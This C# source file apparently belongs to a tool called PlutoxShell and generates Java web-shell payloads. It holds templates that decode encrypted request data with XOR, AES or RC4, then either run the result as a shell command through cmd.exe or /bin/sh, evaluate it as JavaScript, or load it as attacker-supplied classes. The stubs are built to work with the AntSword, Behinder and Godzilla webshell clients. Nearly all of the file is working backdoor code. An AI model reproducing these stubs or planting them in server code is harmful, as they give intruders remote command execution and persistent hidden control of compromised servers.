namespace PlutoxShell.Builtin.Native.Features.Generators;

/// <summary>解码器与协议载荷 Java 模板。</summary>
internal static class MsmapPayloadTemplates
{
    private const string Base64Proc = """
                    try {
                        base64 = Class.forName("java.util.Base64");
                        decoder = base64.getMethod("getDecoder").invoke(base64);
                        bytes = (byte[]) decoder.getClass().getMethod("decode", String.class)
                            .invoke(decoder, payload);
                    } catch (ClassNotFoundException e) {
                        try {
                            base64 = Class.forName("sun.misc.BASE64Decoder");
                            decoder = base64.newInstance();
                            bytes = (byte[]) decoder.getClass().getMethod("decodeBuffer", String.class)
                                .invoke(decoder, payload);
                        } catch (Exception ex) {}
                    } catch (Exception ex) {}
    """;

    internal static string Decoder(MsmapOptions options, bool procedure = false)
    {
        if (procedure) return DecoderProcedure(options.Decoder);
        return options.Decoder switch
        {
            "raw" => """
                    private byte[] decoder(String payload) {
                        return payload.getBytes();
                    }
            """,
            "base64" => """
                    private byte[] decoder(String payload) {
                        return b64decode(payload);
                    }
            """,
            "xor" => CipherHelpers("return cipher(b64decode(payload), \"XOR\", hasher(password, \"MD5\").substring(0, 16).getBytes(), false);", true),
            "aes128" => CipherHelpers("return cipher(b64decode(payload), \"AES\", hasher(password, \"MD5\").substring(0, 16).getBytes(), false);", false),
            "rc4" => Rc4Code,
            _ => throw new InvalidOperationException("未知解码器"),
        };
    }

    private static string CipherHelpers(string decode, bool xor) => $$"""
            private byte[] cipher(byte[] payload, String alg, byte[] key, boolean isEnc) {
                try {
            {{(xor ? """
                    byte[] result = new byte[payload.length];
                    for (int i = 0; i < result.length; i++) {
                        result[i] = (byte) (payload[i] ^ key[i + 1 & 15]);
                    }
                    return result;
            """ : """
                    javax.crypto.Cipher c = javax.crypto.Cipher.getInstance(alg);
                    c.init(isEnc?1:2, new javax.crypto.spec.SecretKeySpec(key, alg));
                    return c.doFinal(payload);
            """)}}
                } catch (Exception e) {
                    return null;
                }
            }

            private String hasher(String str, String alg) {
                try {
                    java.security.MessageDigest h = java.security.MessageDigest.getInstance(alg);
                    h.update(str.getBytes(), 0, str.length());
                    return new java.math.BigInteger(1, h.digest()).toString(16);
                } catch (Exception e) {
                    return null;
                }
            }

            private byte[] decoder(String payload) {
                {{decode}}
            }
    """;

    private const string Rc4Code = """
            private byte[] cipher(byte[] payload, String alg, byte[] key, boolean isEnc) {
                try {
                    StringBuilder hkey = new StringBuilder();
                    for (byte b : key) hkey.append(String.format("%02x", b));
                    byte[] jkey = hkey.toString().getBytes();
                    byte state[] = new byte[256];
                    for (int i = 0; i < 256; i++) state[i] = (byte) i;
                    int index1 = 0, index2 = 0;
                    if (jkey.length == 0) return null;
                    for (int i = 0; i < 256; i++) {
                        index2 = ((jkey[index1] & 0xff) + (state[i] & 0xff) + index2) & 0xff;
                        byte tmp = state[i]; state[i] = state[index2]; state[index2] = tmp;
                        index1 = (index1 + 1) % jkey.length;
                    }
                    int x = 0, y = 0, xorIndex;
                    byte ikey[] = state;
                    byte[] result = new byte[payload.length];
                    for (int i = 0; i < payload.length; i++) {
                        x = (x + 1) & 0xff;
                        y = ((ikey[x] & 0xff) + y) & 0xff;
                        byte tmp = ikey[x]; ikey[x] = ikey[y]; ikey[y] = tmp;
                        xorIndex = ((ikey[x] & 0xff) + (ikey[y] & 0xff)) & 0xff;
                        result[i] = (byte) (payload[i] ^ ikey[xorIndex]);
                    }
                    return result;
                } catch (Exception e) { return null; }
            }

            private byte[] hasher(String str, String alg) {
                try {
                    java.security.MessageDigest h = java.security.MessageDigest.getInstance(alg);
                    return h.digest(str.getBytes());
                } catch (Exception e) { return null; }
            }

            private byte[] decoder(String payload) {
                return cipher(b64decode(payload), "RC4", hasher(password, "SHA-256"), false);
            }
    """;

    private static string DecoderProcedure(string decoder)
    {
        const string declarations = """
                        Class base64;
                        Object decoder;
                        byte[] bytes = null;
                        java.security.MessageDigest h;
        """;
        if (decoder == "raw") return """
                        Class base64;
                        Object decoder;
                        byte[] bytes = payload.getBytes();
        """;
        if (decoder == "base64") return declarations + "\n" + Base64Proc;
        if (decoder == "xor") return declarations + "\n" + Base64Proc + """

                        h = java.security.MessageDigest.getInstance("MD5");
                        h.update(password.getBytes(), 0, password.length());
                        byte[] key = new BigInteger(1, h.digest()).toString(16).substring(0, 16).getBytes();
                        byte[] decoded = new byte[bytes.length];
                        for (int i = 0; i < decoded.length; i++) decoded[i] = (byte) (bytes[i] ^ key[i + 1 & 15]);
                        bytes = decoded;
        """;
        if (decoder == "aes128") return declarations + """
                        javax.crypto.Cipher c;
        """ + "\n" + Base64Proc + """

                        h = java.security.MessageDigest.getInstance("MD5");
                        h.update(password.getBytes(), 0, password.length());
                        byte[] key = new BigInteger(1, h.digest()).toString(16).substring(0, 16).getBytes();
                        c = javax.crypto.Cipher.getInstance("AES");
                        c.init(2, new javax.crypto.spec.SecretKeySpec(key, "AES"));
                        bytes = c.doFinal(bytes);
        """;
        if (decoder == "rc4") return declarations + "\n" + Base64Proc + """

                        h = java.security.MessageDigest.getInstance("SHA-256");
                        byte[] key = h.digest(password.getBytes());
                        StringBuilder hkey = new StringBuilder();
                        for (byte b : key) hkey.append(String.format("%02x", b));
                        byte[] jkey = hkey.toString().getBytes();
                        byte state[] = new byte[256];
                        for (int i = 0; i < 256; i++) state[i] = (byte) i;
                        int index1 = 0, index2 = 0;
                        for (int i = 0; i < 256; i++) {
                            index2 = ((jkey[index1] & 0xff) + (state[i] & 0xff) + index2) & 0xff;
                            byte tmp = state[i]; state[i] = state[index2]; state[index2] = tmp;
                            index1 = (index1 + 1) % jkey.length;
                        }
                        int x = 0, y = 0, xorIndex;
                        byte ikey[] = state;
                        byte[] decoded = new byte[bytes.length];
                        for (int i = 0; i < bytes.length; i++) {
                            x = (x + 1) & 0xff;
                            y = ((ikey[x] & 0xff) + y) & 0xff;
                            byte tmp = ikey[x]; ikey[x] = ikey[y]; ikey[y] = tmp;
                            xorIndex = ((ikey[x] & 0xff) + (ikey[y] & 0xff)) & 0xff;
                            decoded[i] = (byte) (bytes[i] ^ ikey[xorIndex]);
                        }
                        bytes = decoded;
        """;
        throw new InvalidOperationException("未知解码器");
    }

    internal static string Stub(MsmapOptions options, bool procedure = false)
    {
        if (procedure) return StubProcedure(options.Stub);
        return options.Stub switch
        {
            "cmd" => CmdCode,
            "antsword" => AntSwordCode,
            "jspjs" => JspJsCode,
            "behinder" => BehinderCode,
            "godzilla" => GodzillaCode,
            _ => throw new InvalidOperationException("未知载荷"),
        };
    }

    private const string CmdCode = """
            private String stub(String payload, Object request, Object response) throws Exception {
                if (payload == null) return null;
                payload = new String(decoder(payload));
                Process process;
                boolean iswin = System.getProperty("os.name").toLowerCase().startsWith("windows");
                if (iswin) process = Runtime.getRuntime().exec(new String[] {"cmd.exe", "/c", payload});
                else process = Runtime.getRuntime().exec(new String[] {"/bin/sh", "-c", payload});
                java.util.Scanner i = new java.util.Scanner(process.getInputStream()).useDelimiter("\\A");
                java.util.Scanner e = new java.util.Scanner(process.getErrorStream()).useDelimiter("\\A");
                String result = i.hasNext()?i.next():e.hasNext()?e.next():"";
                try { invokeMethod(invokeMethod(response, "getWriter"), "write", result); } catch (Exception ex) {}
                return result;
            }
    """;

    private const string AntSwordCode = """
            private String stub(String payload, Object request, Object response) throws Exception {
                if (payload == null) return null;
                payload = new String(decoder(payload));
                byte[] b = b64decode(payload);
                Constructor constructor = java.security.SecureClassLoader.class.getDeclaredConstructor(ClassLoader.class);
                constructor.setAccessible(true);
                ClassLoader classloader = (ClassLoader) constructor.newInstance(new Object[]{this.getClass().getClassLoader()});
                Method defineMethod = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
                defineMethod.setAccessible(true);
                ((Class) defineMethod.invoke(classloader, b, 0, b.length)).newInstance().equals(request);
                return null;
            }
    """;

    private const string JspJsCode = """
            private String stub(String payload, Object request, Object response) throws Exception {
                if (payload == null) return null;
                payload = new String(decoder(payload));
                String result = (new javax.script.ScriptEngineManager().getEngineByName("js").eval(payload)).toString();
                try { invokeMethod(invokeMethod(response, "getWriter"), "write", result); } catch (Exception e) {}
                return result;
            }
    """;

    private const string BehinderCode = """
            private String stub(String payload, Object request, Object response) throws Exception {
                if (invokeMethod(request, "getMethod").equals("POST")) {
                    payload = (String) invokeMethod(invokeMethod(request, "getReader"),"readLine");
                    java.util.HashMap pageContext = new java.util.HashMap();
                    Object session = invokeMethod(request, "getSession");
                    pageContext.put("request", request);
                    pageContext.put("response", response);
                    pageContext.put("session", session);
                    Method putValue = getMethod(session.getClass(), "putValue", String.class, Object.class);
                putValue.setAccessible(true);
                putValue.invoke(session, "u", hasher(password, "MD5").substring(0, 16));
                    byte[] b = decoder(payload);
                    Constructor constructor = java.security.SecureClassLoader.class.getDeclaredConstructor(ClassLoader.class);
                    constructor.setAccessible(true);
                    ClassLoader classloader = (ClassLoader) constructor.newInstance(new Object[]{this.getClass().getClassLoader()});
                    Method defineMethod = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
                    defineMethod.setAccessible(true);
                    ((Class) defineMethod.invoke(classloader, b, 0, b.length)).newInstance().equals(pageContext);
                }
                return null;
            }
    """;

    private const string GodzillaCode = """
            public String b64encode(byte[] result) {
                Class base64;
                String str = null;
                try {
                    base64 = Class.forName("java.util.Base64");
                    str = (String) invokeMethod(getMethod(base64, "getEncoder").invoke(base64), "encodeToString", result);
                } catch (ClassNotFoundException e) {
                    try {
                        base64 = Class.forName("sun.misc.BASE64Decoder");
                        str = (String) invokeMethod(base64.newInstance(), "encode", result);
                    } catch (Exception ex) {}
                } catch (Exception ex) {}
                return str;
            }

            private String stub(String payload, Object request, Object response) throws Exception {
                if (payload == null) return null;
                byte b[] = decoder(payload);
                if (lock instanceof Class) {
                    java.io.ByteArrayOutputStream arrOut = new java.io.ByteArrayOutputStream();
                    Object f = invokeMethod(lock, "newInstance");
                    f.equals(arrOut); f.equals(request); f.equals(b); f.toString();
                    String fix = hasher(password + hasher(password, "MD5").substring(0, 16), "MD5");
                    String result = fix.substring(0, 16).toUpperCase()+
                        b64encode(cipher(arrOut.toByteArray(), "AES", hasher(password, "MD5").substring(0, 16).getBytes(), true))+
                        fix.substring(16).toUpperCase();
                    try { invokeMethod(invokeMethod(response, "getWriter"), "write", result); } catch (Exception e) {}
                    return result;
                } else {
                    Constructor constructor = java.security.SecureClassLoader.class.getDeclaredConstructor(ClassLoader.class);
                    constructor.setAccessible(true);
                    ClassLoader classloader = (ClassLoader) constructor.newInstance(new Object[]{this.getClass().getClassLoader()});
                    Method defineMethod = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
                    defineMethod.setAccessible(true);
                    lock = defineMethod.invoke(classloader, b, 0, b.length);
                }
                return null;
            }
    """;

    private static string StubProcedure(string stub)
    {
        if (stub == "cmd") return """
                        payload = new String(bytes);
                        Process process;
                        boolean iswin = System.getProperty("os.name").toLowerCase().startsWith("windows");
                        if (iswin) process = Runtime.getRuntime().exec(new String[] {"cmd.exe", "/c", payload});
                        else process = Runtime.getRuntime().exec(new String[] {"/bin/sh", "-c", payload});
                        java.util.Scanner i = new java.util.Scanner(process.getInputStream()).useDelimiter("\\A");
                        java.util.Scanner e = new java.util.Scanner(process.getErrorStream()).useDelimiter("\\A");
                        String result = i.hasNext()?i.next():e.hasNext()?e.next():"";
                        res.getWriter().write(result);
        """;
        if (stub == "antsword") return """
                        payload = new String(bytes);
                        try {
                            base64 = Class.forName("java.util.Base64");
                            decoder = base64.getMethod("getDecoder").invoke(base64);
                            bytes = (byte[]) decoder.getClass().getMethod("decode", String.class).invoke(decoder, payload);
                        } catch (ClassNotFoundException e) {
                            try {
                                base64 = Class.forName("sun.misc.BASE64Decoder");
                                decoder = base64.newInstance();
                                bytes = (byte[]) decoder.getClass().getMethod("decodeBuffer", String.class).invoke(decoder, payload);
                            } catch (Exception ex) {}
                        } catch (Exception ex) {}
                        Constructor constructor = java.security.SecureClassLoader.class.getDeclaredConstructor(ClassLoader.class);
                        constructor.setAccessible(true);
                        ClassLoader classloader = (ClassLoader) constructor.newInstance(new Object[]{this.getClass().getClassLoader()});
                        Method defineMethod = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
                        defineMethod.setAccessible(true);
                        ((Class) defineMethod.invoke(classloader, bytes, 0, bytes.length)).newInstance().equals(req);
        """;
        if (stub == "jspjs") return """
                        payload = new String(bytes);
                        String result = (new javax.script.ScriptEngineManager().getEngineByName("js").eval(payload)).toString();
                        res.getWriter().write(result);
        """;
        if (stub == "godzilla") return """
                        Object god = ((HttpServletRequest) req).getSession().getAttribute("god");
                        if (god instanceof Class) {
                            java.io.ByteArrayOutputStream arrOut = new java.io.ByteArrayOutputStream();
                            Object f = ((Class) god).newInstance();
                            f.equals(arrOut); f.equals(req); f.equals(bytes); f.toString();
                            h.update(password.getBytes(), 0, password.length());
                            String h1 = new BigInteger(1, h.digest()).toString(16);
                            String h2 = password + h1.substring(0, 16);
                            h.update(h2.getBytes(), 0, h2.length());
                            String fix = new BigInteger(1, h.digest()).toString(16);
                            c.init(1, new javax.crypto.spec.SecretKeySpec(key, "AES"));
                            bytes = c.doFinal(arrOut.toByteArray());
                            String str = null;
                            try {
                                base64 = Class.forName("java.util.Base64");
                                Object encoder = base64.getMethod("getEncoder").invoke(base64);
                                str = (String) encoder.getClass().getMethod("encodeToString", byte[].class).invoke(encoder, bytes);
                            } catch (ClassNotFoundException e) {
                                try {
                                    base64 = Class.forName("sun.misc.BASE64Decoder");
                                    Object encoder = base64.newInstance();
                                    str = (String) encoder.getClass().getMethod("encode", byte[].class).invoke(encoder, bytes);
                                } catch (Exception ex) {}
                            } catch (Exception ex) {}
                            String result = fix.substring(0, 16).toUpperCase()+str+fix.substring(16).toUpperCase();
                            res.getWriter().write(result);
                        } else {
                            Constructor constructor = java.security.SecureClassLoader.class.getDeclaredConstructor(ClassLoader.class);
                            constructor.setAccessible(true);
                            ClassLoader classloader = (ClassLoader) constructor.newInstance(new Object[]{this.getClass().getClassLoader()});
                            Method defineMethod = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
                            defineMethod.setAccessible(true);
                            ((HttpServletRequest) req).getSession().setAttribute("god", defineMethod.invoke(classloader, bytes, 0, bytes.length));
                        }
        """;
        throw new InvalidOperationException("JDK JavaX 不支持该载荷");
    }
}
